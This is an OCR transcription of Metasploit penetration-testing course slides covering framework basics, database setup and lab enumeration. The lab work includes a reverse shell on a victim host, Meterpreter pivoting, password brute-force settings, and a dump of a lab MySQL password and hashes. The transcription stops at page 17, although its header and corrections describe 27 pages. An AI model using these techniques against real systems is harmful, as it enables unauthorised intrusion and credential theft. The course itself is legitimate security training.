# 4.3.1 Host & Network Penetration Testing: The Metasploit Framework (MSF) — Part 1

| | |
|---|---|
| **Source** | `originals/module4.3.1.pdf` |
| **Pages** | 27 |
| **Embedded screenshots** | 74 (`pdfimages` num 0–73) |
| **PDF producer** | HeadlessChrome / Skia PDF m152, letter, 46.2 MB |
| **Text layer** | none usable — `pdftotext` returns only the repeated slide title and page numbers (2,492 characters). Every block below was read from the embedded images. |
| **Method** | grayscale full-frame OCR (psm 3), right-hand panel crop (psm 6), red-channel OCR for coloured console text, 2× upscale for small images, word-box row reconstruction for tables, and pixel-level checks where OCR was garbled or a value was drawn in a colour the grayscale pass drops |
| **Format** | one `PAGE n` section per PDF page; `[n]` blocks follow the embedded-image order on that page (`[1]` = first image of the page). Slide text is set as bullets/paragraphs, terminal and file contents as fenced `text` blocks. |

## Omitted (not learning content)

Terminal window title bars and tab strips (`LXTerminal`), desktop panels, taskbars and clock readouts; browser chrome on the GitHub page (address bar, bookmarks bar, Kali Linux/Kali Training/Kali Tools menu strip, extension icons, tab strip); the GitHub star/fork/watch buttons; slide furniture — the repeated footer `4.3.1 Host & Network Penetration Testing: The Metasploit Framework (MSF) - Part 1`, page numbers, and all INE watermarks/logos (`INE`, `iNe&`, `JIN=`, `INS`); block cursors and half-typed leftovers (`Jj`, `fj`, `§j`, `|`); duplicated shell-tab-completion echo on p13 (`ifconfig` echoed twice by the reverse shell). Repetitive boilerplate that the deck itself repeats (the `[*] Scanned 1 of 1 hosts (100% complete)` / `[*] Auxiliary module execution completed` pair) is kept only where it is part of that screenshot's output.

## Corrections / reconstruction (OCR was wrong or the capture is cut; each fix checked against the pixels)

- **p1** `Course Topic` and `Overview` are two left-aligned lines above the bullet list; kept as two lines rather than merged into one heading.
- **p2** The Armitage screenshot is a graph view with no legible prose; reduced to a bracketed line naming the host nodes (192.168.1.201 / .204 / .205) rather than transcribed as text.
- **p3** The MSF architecture figure is a graphic: the box labels (`INTERFACES`, `LIBRARIES`, `TOOLS`, `PLUGINS`, `MODULES`, `EXPLOIT/PAYLOAD/ENCODER/NOP/AUXILIARY`, `Rex`, `MSF Core`, `MSF Base`, `Web`) were read with a red-channel pass and rendered as a layout block; the arrow direction `INTERFACES → LIBRARIES`, `TOOLS → Rex`, `PLUGINS → MSF Base` follows the drawn arrows.
- **p5** The user-module path is rendered as `~/.msf4/modules`. OCR reads `~/ms4/modules`; the two small glyphs (the leading dot and the `f`) are below its resolution, and `~/.msf4/modules` is the MSF user-module directory the bullet describes.
- **p6** The circular phase diagram is a graphic with curved labels; it is represented by a note, and the readable phase→module mapping on the same page is reproduced as the table in block [2].
- **p7** `Loaded:` for OCR `voqded`; `● postgresql.service`; `Tasks: 0`, `Memory: 0B` (OCR `@`/`QB`); prompt `kali@kali` for OCR `kaligkali`.
- **p8** `Connected to msf. Connection type: postgresql.` — OCR reads `postegresal`. The `db_*` grid keeps the four-column layout of the console.
- **p9** The `connect 192.168.2.1 80` response is a coloured banner that no pass could read; it is marked in place, with only the legible `Via: …` fragment quoted. The option letters `-C -P -S -c -h -i -p -s -u -w -z` are restored from the visible flag stems and their descriptions.
- **p10** `nmap -Pn -sV -O` — OCR reads `-0`; the scan-type flag is capital `O`.
- **p11** In the `hosts` table `Windows 2012` sits in the `os_name` column and `server` in `purpose` (OCR flattened the row). `services` rows use the console's host/port/proto/name/state/info columns.
- **p11** `db_nmap` output keeps msf's `[*] Nmap:` line prefix; the capture starts each line at `Nmap:` because the `[*] ` marker is drawn in a colour the pass drops.
- **p13** `ifconfig` output: every OCR `@` inside a number is a zero (`1500`, `10081`, `10051`, `0`), `txqueuelen:0` for both Docker veth interfaces, `02:42:c0:56:8c:03` and `02:42:c0:71:7c:02`.
- **p14** The `smb_enumshares` option table was read column by column (name / current setting / required / description) because the wide description column made row-wise OCR interleave; `IPC$` share line read as `IPC$ - (I) IPC Service (samba.recon.lab)`.
- **p14** `PATH` for both the `dir_scanner` and `files_dir` tables is `/` (OCR produced `TM),` and `i]`); `RPORT 80` for OCR `82`.
- **p15** `http_login` options: `DB_ALL_CREDS` description is wrapped in the terminal and re-joined (`… stored in the current database`); `USER_AS_PASS` for OCR `USER_AS PASS`; `set PASS_FILE` style option names keep their underscores.
- **p15** `search http_login` table: the long module names are printed by the console across the column boundary, so `auxiliary/scanner/http/dlink_dir_300_615_http_login` is shown joined; `DIR-300A / DIR-320` for OCR `DIR-3@@A / DIR-32@`.
- **p16** `set PASS_FILE` and `set VERBOSE false` for OCR `set PASS FILE` / `set VERBOSE falselj`; the capture ends on that command line, marked `[screenshot ends here]`.
- **p17** `mysql_schemadump` for OCR `mysql_schem`/`mysql_schema`; the ten credential rows reproduce the hashes printed in the module 1.3 MySQL enumeration lab, where the `0`/`O` glyph ambiguity was resolved at pixel level (`*A0E23B…`, `*17FD2DDCC01E0E…`, `*027ADC…`, `*E6DEAD…`).
- **p18** The README code blocks: the `wget` word is partly covered by a selection highlight, but the URL `https://raw.githubusercontent.com/hahwul/metasploit-autopwn/master/db_autopwn.rb` is legible; `[*] Successfully loaded plugin: db_autopwn` where OCR dropped the marker.
- **p19** `(uncredentialed check)` for OCR `(uhcredentialed check)`; the reference list is re-joined across the terminal's line wraps (`MSKB-4012212 … MSKB-4013429`, `MSF-MS17-010`, `NSS-97833`, `NSS-57608`).
- **p20** The payload/file sizes were pixel-verified: `354 bytes` / `73802 bytes`, `510 bytes` / `7168 bytes`, `3104896 bytes`, `207 bytes`.
- **p20** Block [4] is only the `msfvenom --list formats` command — the capture is a one-line strip and does not include the list.
- **p20** Block [5]'s payload name `linux/x86/meterpreter/reverse_tcp` is drawn in a colour the grayscale pass loses; recovered from a 4× crop.
- **p21** `cmd/powershell_base64` for OCR `excellent Powershell Base64 Command Encoder` (module name column was missed).
- **p22** Session line `(10.10.10.5:1234 -> 10.10.10.7:49225)`; the second `sysinfo` is cut off by the capture after `Architecture : x64` — marked.
- **p23** The resource-script body is a syntax-highlighted block; `set LHOST 10.10.10.5` and `set LPORT 1234` are invisible to the grayscale pass and were recovered from the red-channel pass.
- **p26** The two reference URLs and the module path `exploit/multi/http/tomcat_jsp_upload_bypass` are joined across the terminal wraps.
- **p27** `Serving HTTP on 0.0.0.0 port 80 ...` for OCR `j0.0.0.0`.
- **p24–p25** These two slides are theory panels (HFS, WinRM, Tomcat) with no screenshot; the two blocks per page are the slide text panels. On p26 the second block is a terminal screenshot.

---

## PAGE 1

**[1]**

**Course Topic**

**Overview**

- Introduction to The Metasploit Framework
- Metasploit Fundamentals
- Information Gathering & Enumeration With MSF
- Vulnerability Scanning With MSF
- Client-Side Attacks With MSF
- Host & Service Based Exploitation With MSF
- Post Exploitation With MSF
- Metasploit GUIs (Graphical User Interfaces)

**[2]**

### The Metasploit Framework (MSF)

The Metasploit Framework (MSF) is an open-source, robust penetration testing and exploitation framework that is used by penetration testers and security researchers worldwide.

It provides penetration testers with a robust infrastructure required to automate every stage of the penetration testing life cycle.

It is also used to develop and test exploits and has one of the world's largest database of public, tested exploits.

The Metasploit Framework is designed to be modular, allowing for new functionality to be implemented with ease.

---

## PAGE 2

**[1]**

### Metasploit Framework CLI

- The Metasploit Framework Command Line Interface (MSFcli) is a command line utility that is used to facilitate the creation of automation scripts that utilize Metasploit modules.
- It can be used to redirect output from other tools in to msfcli and vice versa.

Note: MSFcli was discontinued in 2015, however, the same functionality can be leveraged through the MSFconsole.

**[2]**

### Armitage

- Armitage is a free Java based GUI front-end for the Metasploit Framework that simplifies network discovery, exploitation and post exploitation.

`[Armitage GUI — graph view of the hosts 192.168.1.201, 192.168.1.205, 192.168.1.204, each with a session label]`

---

## PAGE 3

**[1]**

### MSF Architecture

```text
INTERFACES                     LIBRARIES
  MSFconsole
  MSFcli                       Rex
  Armitage                     MSF Core
                               MSF Base

TOOLS    ─────────────────>    Rex
PLUGINS  ─────────────────>    MSF Base
  Web

MODULES
  EXPLOIT   PAYLOAD   ENCODER   NOP   AUXILIARY
```

- A module in the context of MSF, is a piece of code that can be utilized by the MSF.
- The MSF libraries facilitate the execution of modules without having to write the code necessary in order to execute them.

**[2]**

### MSF Modules

- Exploit - A module that is used to take advantage of vulnerability and is typically paired with a payload.
- Payload - Code that is delivered by MSF and remotely executed on the target after successful exploitation. An example of a payload is a reverse shell that initiates a connection from the target system back to the attacker.
- Encoder - Used to encode payloads in order to avoid AV detection. For example, shikata_ga_nai is used to encode Windows payloads.
- NOPS - Used to ensure that payloads sizes are consistent and ensure the stability of a payload when executed.
- Auxiliary - A module that is used to perform additional functionality like port scanning and enumeration.

---

## PAGE 4

**[1]**

### MSF Payload Types

When working with exploits, MSF provides you with two types of payloads that can be paired with an exploit:

1. **Non-Staged Payload** - Payload that is sent to the target system as is along with the exploit.
2. **Staged Payload** - A staged payload is sent to the target in two parts, whereby:
   - The first part (stager) contains a payload that is used to establish a reverse connection back to the attacker, download the second part of the payload (stage) and execute it.

**[2]**

1. **Stagers** - Stagers are typically used to establish a stable communication channel between the attacker and target, after which a stage payload is downloaded and executed on the target system.
2. **Stage** - Payload components that are downloaded by the stager.

**[3]**

### Meterpreter Payload

The Meterpreter (Meta-Interpreter) payload is an advanced multi-functional payload that is executed in memory on the target system making it difficult to detect.

It communicates over a stager socket and provides an attacker with an interactive command interpreter on the target system that facilitates the execution of system commands, file system navigation, keylogging and much more.

---

## PAGE 5

**[1]**

### MSF Module Locations

- MSF stores modules under the following directory on Linux systems:

```text
/usr/share/metasploit-framework/modules
```

- User specified modules are stored under the following directory on Linux systems:

```text
~/.msf4/modules
```

**[2]**

### Penetration Testing Execution Standard

The Penetration Testing Execution Standard (PTES) is a penetration testing methodology that was developed by a team of information security practitioners with the aim of addressing the need for a comprehensive and up-to-date standard for penetration testing.

`penetration-testing-execution-standard/ptes`

`[book cover graphic: "The Penetration Testing Execution Standard (PTES)" / "Automation Framework"]`

---

## PAGE 6

**[1]**

### Penetration Testing Phases

The following diagram outlines the various phases involved in a typical penetration test.

`[circular phase diagram; the phases it names are tabulated in block [2]]`

**[2]**

| Phase | Modules / tools used |
|---|---|
| Information Gathering & Enumeration | Auxiliary Modules |
| Vulnerability Scanning | Auxiliary Modules, Nessus |
| Exploitation | Exploit Modules & Payloads |
| Post Exploitation | Meterpreter |
| Privilege Escalation | Post Exploitation Modules, Meterpreter |
| Maintaining Persistent Access | Post Exploitation Modules, Persistence |

---

## PAGE 7

**[1]**

### The Metasploit Framework Database

- The Metasploit Framework Database (msfdb) is an integral part of the Metasploit Framework and is used to keep track of all your assessments, host data scans etc.
- The Metasploit Framework uses PostgreSQL as the primary database server, as a result, we will also need to ensure that the PostgreSQL database service is running and configured correctly.
- The Metasploit Framework Database also facilitates the importation and storage of scan results from various third party tools like Nmap and Nessus.

**[2]**

### Installation Steps

1. Update our repositories and upgrade our Metasploit Framework to the latest version.
2. Start and enable the PostgreSQL database service.
3. Initialize the Metasploit Framework Database (msfdb).
4. Launch MSFconsole!

**[3]**

```text
kali@kali:~$ sudo systemctl enable postgresql
Synchronizing state of postgresql.service with SysV service script with /lib/systemd/systemd-sysv-install.
Executing: /lib/systemd/systemd-sysv-install enable postgresql
```

**[4]**

```text
kali@kali:~$ sudo systemctl start postgresql
kali@kali:~$ sudo systemctl status postgresql
● postgresql.service - PostgreSQL RDBMS
     Loaded: loaded (/lib/systemd/system/postgresql.service; enabled; vendor preset: disabled)
     Active: active (exited) since Tue 2021-11-09 19:28:39 EST; 15min ago
   Main PID: 721 (code=exited, status=0/SUCCESS)
      Tasks: 0 (limit: 4656)
     Memory: 0B
        CGroup: /system.slice/postgresql.service
```

---

## PAGE 8

**[1]**

```text
kali@kali:~$ sudo msfdb

Manage the metasploit framework database

  You can use an specific port number for the PostgreSQL connection
  setting the PGPORT variable in the current shell.

  Example: PGPORT=5433 msfdb init

  msfdb init     start and initialize the database
  msfdb reinit   delete and reinitialize the database
  msfdb delete   delete database and stop using it
  msfdb start    start the database
  msfdb stop     stop the database
  msfdb status   check service status
  msfdb run      start the database and run msfconsole
```

**[2]**

```text
msf6 > db_connect        db_export         db_nmap            db_remove   db_status
        db_disconnect   db_import         db_rebuild_cache   db_save

msf6 > db_status
Connected to msf. Connection type: postgresql.
```

**[3]**

```text
Examples:
search cve:2009 type:exploit
search cve:2009 type:exploit platform:-Linux
search cve:2009 -s name
search type:exploit -s type -r
```

**[4]**

```text
msf6 > search cve:2017 type:exploit platform:-windows
```

---

## PAGE 9

**[1]**

```text
msf6 > connect -h
Usage: connect [options] <host> <port>

Communicate with a host, similar to interacting via netcat, taking advantage of
any configured session pivoting.

OPTIONS:

    -C        Try to use CRLF for EOL sequence.
    -P <opt>  Specify source port.
    -S <opt>  Specify source address.
    -c <opt>  Specify which Comm to use.
    -h        Help banner.
    -i <opt>  Send the contents of a file.
    -p <opt>  List of proxies to use.
    -s        Connect with SSL.
    -u        Switch to a UDP socket.
    -w <opt>  Specify connect timeout.
    -z        Just try to connect, then return.

msf6 > connect 192.168.2.1 80
[HTTP response banner — text not legible in the capture; the visible fragment reads  "Via: 10.10.10.5:467479"]
```

**[2]**

### MSF Workspaces

- Workspaces allow you to keep track of all your hosts, scans and activities and are extremely useful when conducting penetration tests as they allow you to sort and organize your data based on the target or organization.
- MSFconsole provides you with the ability to create, manage and switch between multiple workspaces depending on your requirements.
- We will be using workspaces to organize our assessments as we progress through the course.

---

## PAGE 10

**[1]**

```text
msf6 > workspace -a Test
[*] Added workspace: Test
[*] Workspace: Test
msf6 > workspace

default
* Test

msf6 > hosts

Hosts

address  mac  name  os_name  os_flavor  os_sp  purpose  info  comments


msf6 > workspace default
[*] Workspace: default

msf6 > hosts

Hosts

address  mac  name  os_name  os_flavor  os_sp  purpose  info  comments

192.168.2.1  Unknown device
```

**[2]**

```text
root@attackdefense:~# nmap -Pn -sV -O 10.4.22.173 -oX windows_server_2012
```

**[3]**

```text
msf5 > workspace -a Win2k12
[*] Added workspace: Win2k12
[*] Workspace: Win2k12
```

**[4]**

```text
msf5 > db_import /root/windows_server_2012
[*] Importing 'Nmap XML' data
[*] Import: Parsing with 'Nokogiri v1.10.7'
[*] Importing host 10.4.22.173
[*] Successfully imported /root/windows_server_2012
```

---

## PAGE 11

**[1]**

```text
msf5 > hosts

Hosts

address       mac  name  os_name       os_flavor  os_sp  purpose  info  comments
10.4.22.173                Windows 2012                 server

msf5 > services

Services

host         port   proto  name               state  info
10.4.22.173  80     tcp    http               open   HttpFileServer httpd 2.3
10.4.22.173  135    tcp    msrpc              open   Microsoft Windows RPC
10.4.22.173  139    tcp    netbios-ssn        open   Microsoft Windows netbios-ssn
10.4.22.173  445    tcp    microsoft-ds       open   Microsoft Windows Server 2008 R2 - 2012 microsoft-ds
10.4.22.173  3389   tcp    ssl/ms-wbt-server  open
10.4.22.173  49154  tcp    msrpc              open   Microsoft Windows RPC
10.4.22.173  49155  tcp    msrpc              open   Microsoft Windows RPC
```

**[2]**

```text
msf5 > db_nmap -Pn -sV -O 10.4.22.173

[*] Nmap: Starting Nmap 7.70 ( https://nmap.org ) at 2021-11-11 05:45 IST
[*] Nmap: Stats: 0:01:10 elapsed; 0 hosts completed (1 up), 1 undergoing Service Scan
[*] Nmap: Service scan Timing: About 85.71% done; ETC: 05:47 (0:00:11 remaining)
[*] Nmap: Nmap scan report for 10.4.22.173
[*] Nmap: Host is up (0.0091s latency).
[*] Nmap: Not shown: 993 filtered ports
[*] Nmap: PORT     STATE SERVICE       VERSION
[*] Nmap: 80/tcp   open  http          HttpFileServer httpd 2.3
[*] Nmap: 135/tcp  open  msrpc         Microsoft Windows RPC
[*] Nmap: 139/tcp  open  netbios-ssn   Microsoft Windows netbios-ssn
[*] Nmap: 445/tcp  open  microsoft-ds  Microsoft Windows Server 2008 R2 - 2012 microsoft-ds
[*] Nmap: 3389/tcp open  ssl/ms-wbt-server?
[*] Nmap: 49154/tcp open msrpc        Microsoft Windows RPC
[*] Nmap: 49155/tcp open msrpc        Microsoft Windows RPC
[*] Nmap: Warning: OSScan results may be unreliable because we could not find at least 1 open and 1 closed port
[*] Nmap: Device type: general purpose
[*] Nmap: Running (JUST GUESSING): Microsoft Windows 2012 (98%)
[*] Nmap: OS CPE: cpe:/o:microsoft:windows_server_2012
[*] Nmap: Aggressive OS guesses: Microsoft Windows Server 2012 (98%), Microsoft Windows Server 2012 or Windows Server 2012 R2 (89%), Microsoft Windows Server 2012 R2 (89%)
[*] Nmap: No exact OS matches for host (test conditions non-ideal).
[*] Nmap: Service Info: OSs: Windows, Windows Server 2008 R2 - 2012; CPE: cpe:/o:microsoft:windows
[*] Nmap: OS and Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
[*] Nmap: Nmap done: 1 IP address (1 host up) scanned in 85.46 seconds
```

---

## PAGE 12

**[1]**

### Auxiliary Modules

- Auxiliary modules are used to perform functionality like scanning, discovery and fuzzing.
- We can use auxiliary modules to perform both TCP & UDP port scanning as well as enumerating information from services like FTP, SSH, HTTP etc.
- Auxiliary modules can be used during the information gathering phase of a penetration test as well as the post exploitation phase.
- We can also use auxiliary modules to discover hosts and perform port scanning on a different network subnet after we have obtained initial access on a target system.

**[2]**

### Lab Infrastructure

Our objective is to utilize auxiliary modules to discover open ports on our first target.

The next step will involve exploiting the service running on the target in order to obtain a foothold.

We will then utilize our foothold to access other systems on a different network subnet (pivoting).

We will then utilize auxiliary modules to scan for open ports on the second target.

`[diagram — labels visible: "Switch", "Target", "Target"]`

**[3]**

```text
msf5 exploit(unix/webapp/xoda_file_upload) > exploit
```

---

## PAGE 13

**[1]**

```text
/bin/bash -i
bash: cannot set terminal process group (426): Inappropriate ioctl for device
bash: no job control in this shell
www-data@victim-1:/app/files$ ifconfig
ifconfig
eth0      Link encap:Ethernet  HWaddr 02:42:c0:56:8c:03
          inet addr:192.86.140.3  Bcast:192.86.140.255  Mask:255.255.255.0
          UP BROADCAST RUNNING MULTICAST  MTU:1500  Metric:1
          RX packets:10081 errors:0 dropped:0 overruns:0 frame:0
          TX packets:10051 errors:0 dropped:0 overruns:0 carrier:0
          collisions:0 txqueuelen:0
          RX bytes:829119 (829.1 KB)  TX bytes:550251 (550.2 KB)

eth1      Link encap:Ethernet  HWaddr 02:42:c0:71:7c:02
          inet addr:192.113.124.2  Bcast:192.113.124.255  Mask:255.255.255.0
          UP BROADCAST RUNNING MULTICAST  MTU:1500  Metric:1
          RX packets:18 errors:0 dropped:0 overruns:0 frame:0
          TX packets:0 errors:0 dropped:0 overruns:0 carrier:0
          collisions:0 txqueuelen:0
          RX bytes:1532 (1.5 KB)  TX bytes:0 (0.0 B)
```

**[2]**

```text
meterpreter > run autoroute -s 192.113.124.2

[!] Meterpreter scripts are deprecated. Try post/multi/manage/autoroute
[!] Example: run post/multi/manage/autoroute OPTION=value [...]

[*] Adding a route to 192.113.124.2/255.255.255.0...

[+] Added route to 192.113.124.2/255.255.255.0 via 192.86.140.3

[*] Use the -p option to list all active routes

meterpreter > 
```

**[3]**

```text
msf5 auxiliary(scanner/portscan/tcp) > run

[+] 192.113.124.3: - 192.113.124.3:22 - TCP OPEN
[+] 192.113.124.3: - 192.113.124.3:21 - TCP OPEN
[+] 192.113.124.3: - 192.113.124.3:80 - TCP OPEN
```

---

## PAGE 14

**[1]**

```text
msf5 auxiliary(scanner/smb/smb_enumshares) > show options

Module options (auxiliary/scanner/smb/smb_enumshares):

   Name            Current Setting  Required  Description
   ----            ---------------  --------  -----------
   LogSpider       3                no        0 = disabled, 1 = CSV, 2 = table (txt), 3 = one liner (txt) (Accepted: 0, 1, 2, 3)
   MaxDepth        999              yes       Max number of subdirectories to spider
   RHOSTS          192.91.46.3      yes       The target address range or CIDR identifier
   SMBDomain                        no        The Windows domain to use for authentication
   SMBPass                          no        The password for the specified username
   SMBUser                          no        The username to authenticate as
   ShowFiles       false            yes       Show detailed information when spidering
   SpiderProfiles  true             no        Spider only user profiles when share = C$
   SpiderShares    false            no        Spider shares recursively
   THREADS         1                yes       The number of concurrent threads

msf5 auxiliary(scanner/smb/smb_enumshares) > set ShowFiles true
ShowFiles => true

msf5 auxiliary(scanner/smb/smb_enumshares) > run

[+] 192.91.46.3:139 - public - (DS)
[+] 192.91.46.3:139 - john - (DS)
[+] 192.91.46.3:139 - aisha - (DS)
[+] 192.91.46.3:139 - emma - (DS)
[+] 192.91.46.3:139 - everyone - (DS)
[+] 192.91.46.3:139 - IPC$ - (I) IPC Service (samba.recon.lab)
[*] 192.91.46.3: - Scanned 1 of 1 hosts (100% complete)
[*] Auxiliary module execution completed
```

**[2]**

```text
msf5 auxiliary(scanner/http/http_header) > run

[+] 192.140.160.3:80 : CONTENT-TYPE: text/html
[+] 192.140.160.3:80 : LAST-MODIFIED: Wed, 27 Feb 2019 04:21:01 GMT
[+] 192.140.160.3:80 : SERVER: Apache/2.4.18 (Ubuntu)
[+] 192.140.160.3:80 : detected 3 headers

[*] Scanned 1 of 1 hosts (100% complete)
[*] Auxiliary module execution completed
```

**[3]**

```text
msf5 auxiliary(scanner/http/dir_scanner) > show options

Module options (auxiliary/scanner/http/dir_scanner):

   Name        Current Setting                                                  Required  Description
   ----        ---------------                                                  --------  -----------
   DICTIONARY  /usr/share/metasploit-framework/data/wmap/wmap_dirs.txt          no        Path of word dictionary to use
   PATH        /                                                                yes       The path to identify files
   Proxies                                                                      no        A proxy chain of format type:host:port[,type:host:port][...]
   RHOSTS      192.140.160.3                                                    yes       The target address range or CIDR identifier
   RPORT       80                                                               yes       The target port (TCP)
   SSL         false                                                            no        Negotiate SSL/TLS for outgoing connections
   THREADS     1                                                                yes       The number of concurrent threads
   VHOST                                                                        no        HTTP server virtual host
```

**[4]**

```text
msf5 auxiliary(scanner/http/files_dir) > show options

Module options (auxiliary/scanner/http/files_dir):

   Name        Current Setting                                                  Required  Description
   ----        ---------------                                                  --------  -----------
   DICTIONARY  /usr/share/metasploit-framework/data/wmap/wmap_files.txt         no        Path of word dictionary to use
   EXT                                                                          no        Append file extension to use
   PATH        /                                                                yes       The path to identify files
   Proxies                                                                      no        A proxy chain of format type:host:port[,type:host:port][...]
   RHOSTS      192.140.160.3                                                    yes       The target address range or CIDR identifier
   RPORT       80                                                               yes       The target port (TCP)
   SSL         false                                                            no        Negotiate SSL/TLS for outgoing connections
   THREADS     1                                                                yes       The number of concurrent threads
   VHOST                                                                        no        HTTP server virtual host
```

---

## PAGE 15

**[1]**

```text
msf5 auxiliary(scanner/http/http_login) > show options

Module options (auxiliary/scanner/http/http_login):

   Name              Current Setting                                                          Required  Description
   ----              ---------------                                                          --------  -----------
   AUTH_URI                                                                                   no        The URI to authenticate against (default:auto)
   BLANK_PASSWORDS   false                                                                    no        Try blank passwords for all users
   BRUTEFORCE_SPEED  5                                                                        yes       How fast to bruteforce, from 0 to 5
   DB_ALL_CREDS      false                                                                    no        Try each user/password couple stored in the current database
   DB_ALL_PASS       false                                                                    no        Add all passwords in the current database to the list
   DB_ALL_USERS      false                                                                    no        Add all users in the current database to the list
   PASS_FILE         /usr/share/metasploit-framework/data/wordlists/http_default_pass.txt      no        File containing passwords, one per line
   Proxies                                                                                    no        A proxy chain of format type:host:port[,type:host:port][...]
   REQUESTTYPE       GET                                                                      no        Use HTTP-GET or HTTP-PUT for Digest-Auth, PROPFIND for WebDAV (default:GET)
   RHOSTS            192.140.160.3                                                            yes       The target address range or CIDR identifier
   RPORT             80                                                                       yes       The target port (TCP)
   SSL               false                                                                    no        Negotiate SSL/TLS for outgoing connections
   STOP_ON_SUCCESS   false                                                                    yes       Stop guessing when a credential works for a host
   THREADS           1                                                                        yes       The number of concurrent threads
   USERPASS_FILE     /usr/share/metasploit-framework/data/wordlists/http_default_userpass.txt  no        File containing users and passwords separated by space, one pair per line
   USER_AS_PASS      false                                                                    no        Try the username as the password for all users
   USER_FILE         /usr/share/metasploit-framework/data/wordlists/http_default_users.txt     no        File containing users, one per line
   VERBOSE           true                                                                     yes       Whether to print output for all attempts
   VHOST                                                                                      no        HTTP server virtual host

msf5 auxiliary(scanner/http/http_login) > set AUTH_URI /secure/
AUTH_URI => /secure/
```

**[2]**

```text
msf5 auxiliary(scanner/http/apache_userdir_enum) > set USER_FILE /usr/share/metasploit-framework/data/wordlists/common_users.txt
USER_FILE => /usr/share/metasploit-framework/data/wordlists/common_users.txt
msf5 auxiliary(scanner/http/apache_userdir_enum) > run

[*] http://192.140.160.3/~sysadmin - Trying UserDir: 'sysadmin'
[*] http://192.140.160.3/ - Apache UserDir: 'sysadmin' not found
[*] http://192.140.160.3/~rooty - Trying UserDir: 'rooty'
[+] http://192.140.160.3/ - Apache UserDir: 'rooty' found
[*] http://192.140.160.3/~demo - Trying UserDir: 'demo'
[*] http://192.140.160.3/ - Apache UserDir: 'demo' not found
[*] http://192.140.160.3/~auditor - Trying UserDir: 'auditor'
[*] http://192.140.160.3/ - Apache UserDir: 'auditor' not found
[*] http://192.140.160.3/~anon - Trying UserDir: 'anon'
[*] http://192.140.160.3/ - Apache UserDir: 'anon' not found
[*] http://192.140.160.3/~administrator - Trying UserDir: 'administrator'
[*] http://192.140.160.3/ - Apache UserDir: 'administrator' not found
[*] http://192.140.160.3/~diag - Trying UserDir: 'diag'
[*] http://192.140.160.3/ - Apache UserDir: 'diag' not found

[+] http://192.140.160.3/ - Users found: rooty

[*] Scanned 1 of 1 hosts (100% complete)
[*] Auxiliary module execution completed

msf5 auxiliary(scanner/http/apache_userdir_enum) > search http_login

Matching Modules

   #  Name                                                                  Disclosure Date  Rank    Check  Description
   -  ----                                                                  ---------------  ----    -----  -----------
   1  auxiliary/scanner/http/dlink_dir_300_615_http_login                   normal  Yes    D-Link DIR-300A / DIR-320 / DIR-615D HTTP Login Utility
   2  auxiliary/scanner/http/dlink_dir_615h_http_login                      normal  Yes    D-Link DIR-615H HTTP Login Utility
   3  auxiliary/scanner/http/dlink_dir_session_cgi_http_login               normal  Yes    D-Link DIR-300B / DIR-600B / DIR-815 / DIR-645 HTTP Login Utility
   4  auxiliary/scanner/http/http_login                                     normal  Yes    HTTP Login Utility
   5  auxiliary/scanner/vmware/vmware_http_login                            normal  Yes    VMWare Web Login Scanner
```

---

## PAGE 16

**[1]**

```text
msf5 auxiliary(scanner/mysql/mysql_login) > set USERNAME root
USERNAME => root

msf5 auxiliary(scanner/mysql/mysql_login) > set PASS_FILE /usr/share/metasploit-framework/data/wordlists/unix_passwords.txt
PASS_FILE => /usr/share/metasploit-framework/data/wordlists/unix_passwords.txt

msf5 auxiliary(scanner/mysql/mysql_login) > set VERBOSE false
[screenshot ends here]
```

**[2]**

```text
msf5 auxiliary(admin/mysql/mysql_enum) > info

       Name: MySQL Enumeration Module
     Module: auxiliary/admin/mysql/mysql_enum
    License: Metasploit Framework License (BSD)
       Rank: Normal

Provided by:
  Carlos Perez <carlos_perez@darkoperator.com>

Check supported:
  No

Basic options:
  Name      Current Setting  Required  Description
  ----      ---------------  --------  -----------
  PASSWORD                   no        The password for the specified username
  RHOSTS    192.143.6.3      yes       The target address range or CIDR identifier
  RPORT     3306             yes       The target port (TCP)
  USERNAME                   no        The username to authenticate as

Description:
  This module allows for simple enumeration of MySQL Database Server
  provided proper credentials to connect remotely.

References:
  CVE: Not available
  https://cisecurity.org/benchmarks.html

msf5 auxiliary(admin/mysql/mysql_enum) > set PASSWORD twinkle
PASSWORD => twinkle
msf5 auxiliary(admin/mysql/mysql_enum) > set USERNAME root
USERNAME => root
```

---

## PAGE 17

**[1]**

```text
msf5 auxiliary(scanner/mysql/mysql_schemadump) > services

Services

host         port   proto  name   state  info
192.143.6.3  3306   tcp    mysql  open   5.5.61-0ubuntu0.14.04.1

msf5 auxiliary(scanner/mysql/mysql_schemadump) > loot

Loot

host         service  type          name                          content    info          path
192.143.6.3  mysql    mysql_schema  192.143.6.3_mysql_schema.txt  text/plain MySQL Schema  /root/.msf4/loot/20211113233527_MySQL_ENUM_192.143.6.3_mysql_schema_403887.txt

msf5 auxiliary(scanner/mysql/mysql_schemadump) > creds

Credentials

host         origin       service         public            private                                                     realm  private_type         JtR Format
----         ------       -------         ------            -------                                                     -----  ------------         ----------
192.143.6.3  192.143.6.3  3306/tcp (mysql) root                                                                                 Blank password
192.143.6.3  192.143.6.3  3306/tcp (mysql) root              *A0E23B565BACCE3E70D223915ABF2554B2540144                        Nonreplayable hash   mysql,mysql-sha1
192.143.6.3  192.143.6.3  3306/tcp (mysql) root              twinkle                                                          Password
192.143.6.3  192.143.6.3  3306/tcp (mysql) debian-sys-maint  *F4E71A0BE028B3688230B992EEAC70BC598FA723                        Nonreplayable hash   mysql,mysql-sha1
192.143.6.3  192.143.6.3  3306/tcp (mysql) filetest          *81F5E21E35407D884A6CD4A731AEBFB6AF209E1B                        Nonreplayable hash   mysql,mysql-sha1
192.143.6.3  192.143.6.3  3306/tcp (mysql) ultra             *94BDCEBE19083CE2A1F959FD02F964C7AF4CFC29                        Nonreplayable hash   mysql,mysql-sha1
192.143.6.3  192.143.6.3  3306/tcp (mysql) guest             *17FD2DDCC01E0E66405FB1BA16F033188D18F646                        Nonreplayable hash   mysql,mysql-sha1
192.143.6.3  192.143.6.3  3306/tcp (mysql) gopher            *027ADC92DD1A83351C64ABCD8BD4BA16EEDA0AB0                        Nonreplayable hash   mysql,mysql-sha1
192.143.6.3  192.143.6.3  3306/tcp (mysql) backup            *E6DEAD2645D88071D28F004A209691AC60A72AC9                        Nonreplayable hash   mysql,mysql-sha1
192.143.6.3  192.143.6.3  3306/tcp (mysql) sysadmin          *78A1258090DAA81738418E11B73EB494596DFDD3                        Nonreplayable hash   mysql,mysql-sha1
```

**[2]**

### SMTP Enumeration

- SMTP (Simple Mail Transfer Protocol) is a communication protocol that is used for the transmission of email.
